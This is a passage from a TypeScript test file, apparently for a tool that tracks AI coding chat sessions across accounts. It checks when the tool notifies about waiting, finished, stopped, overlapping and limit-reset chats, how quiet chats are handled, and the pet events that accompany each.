  const p = alone.track("", rows(NOW + 60000, [["waits", "waiting", asks], ["done", "done", { reason: "failed" }]]), NOW + 62000, undefined, QUIET);
  assert.deepEqual([p.notices.length, p.sound], [0, ""]);
  // the same, Notify me on: each says so
  const on = new TransitionTracker();
  on.track("", rows(NOW, [["waits", "working"], ["done", "working"], ["stopped", "working"]]), NOW, undefined, OPTS);
  const all = on.track("", rows(NOW + 60000, [["waits", "waiting"], ["done", "idle"], ["stopped", "idle", { stopped: LIMIT }]]), NOW + 60000, undefined, OPTS);
  assert.deepEqual(all.notices.map((n) => n.kind), ["waiting", "done", "stopped"]);
  assert.equal(all.finished.some((f) => f.quiet), false);
});

test("a reset names only chats that aren't quiet, and none comes when all are", () => {
  const stopped = (over: boolean) => ({ stopped: { ...LIMIT, resetsAt: over ? null : NOW + 60000, over } });
  const at = (over: boolean, names: string[]) => rows(NOW, names.map((n): [string, SessionState, object] => [n, "idle", stopped(over)]));
  const t = new TransitionTracker();
  t.limitResets("", at(false, ["quiet-1", "loud", "quiet-2"]), undefined, QUIET);
  const r = t.limitResets("", at(true, ["quiet-1", "loud", "quiet-2"]), undefined, QUIET);
  assert.deepEqual(r.notices.map((n) => [n.title, n.body, n.session.name]), [["personal: the usage limit reset", "loud can go on", "loud"]]);
  assert.equal(r.sound, "done");
  assert.deepEqual(r.petEvents.map((e) => e.text), ["quiet-1 can go on!", "loud can go on!", "quiet-2 can go on!"], "every pet cheers");
  const quiet = new TransitionTracker();
  quiet.limitResets("ssh:lab", at(false, ["quiet-1", "quiet-2"]), "lab", QUIET);
  const none = quiet.limitResets("ssh:lab", at(true, ["quiet-1", "quiet-2"]), "lab", QUIET);
  assert.deepEqual([none.notices.length, none.sound, none.petEvents.length], [0, "", 2]);
});

test("an overlap notifies unless both chats are quiet", () => {
  const files = (other: string) => ({ overlaps: [{ key: other, name: other, sessionId: other, chatId: other, profileDir: ".claude", count: 1, files: ["src/x.py"] }] });
  const both = (on: boolean, a: string, b: string) => rows(NOW, on ? [[a, "working", files(b)], [b, "working", files(a)]] : []);
  for (const [a, b, told] of [["quiet-a", "loud", 1], ["loud", "quiet-b", 1], ["quiet-a", "quiet-b", 0]] as const) {
    const t = new TransitionTracker();
    t.overlaps("", both(false, a, b), undefined, QUIET);
    const r = t.overlaps("", both(true, a, b), undefined, QUIET);
    assert.equal(r.notices.length, told, `${a} and ${b}`);
    assert.equal(r.petEvents.length, 1, "the pets wave all the same");
  }
});

// A shared chat open on two accounts has a row on each: one chat, told of once, by the row that calls for you
test("a chat open on two accounts is told of once, by its most urgent row, and stays one when it moves", () => {
  const [work] = oneChat("idle", NOW), OTHER = ".claude-other";
  const on = (a: [SessionState, number], b?: [SessionState, number]): Group[] => [
    { ...work, sessions: [{ ...work.sessions[0], state: a[0], since: a[1] }] },
    ...(b ? [{ ...work, id: "other", sessions: [{ ...work.sessions[0], profileDir: OTHER, state: b[0], since: b[1] }] }] : []),
  ];
  const there = petKeyOf({ ...work.sessions[0], profileDir: OTHER });
  const t = new TransitionTracker();
  t.track("", on(["working", NOW - 60000], ["working", NOW - 50000]), NOW, undefined, OPTS);
  const asks = t.track("", on(["working", NOW - 60000], ["waiting", NOW + 1000]), NOW + 1000, undefined, OPTS);
  assert.deepEqual(asks.notices.map((n) => [n.kind, n.key]), [["waiting", there]], "named by the row that asks");
  const both = t.track("", on(["waiting", NOW + 2000], ["waiting", NOW + 1000]), NOW + 2000, undefined, OPTS);
  assert.equal(both.notices.length, 0, "it needs you already");
  // one ends while the other works: not finished yet; then both rest: finished, once, with the whole turn's time
  assert.equal(t.track("", on(["idle", NOW + 60000], ["working", NOW + 3000]), NOW + 60000, undefined, OPTS).notices.length, 0);
  const done = t.track("", on(["idle", NOW + 60000], ["done", NOW + 120000]), NOW + 120000, undefined, OPTS);
  assert.deepEqual([done.notices.map((n) => [n.kind, n.key]), done.finished.length], [[["done", there]], 1]);
  assert.match(done.notices[0].body, /Took 3m/);
  // moved while it worked: still the one chat, finished on the other account
  const m = new TransitionTracker();
  m.track("", on(["working", NOW]), NOW, undefined, OPTS);
  m.track("", [on(["idle", NOW], ["working", NOW + 1000])[1]], NOW + 1000, undefined, OPTS);
  assert.deepEqual(m.track("", [on(["idle", NOW], ["idle", NOW + 60000])[1]], NOW + 60000, undefined, OPTS).notices.map((n) => n.key), [there]);
});
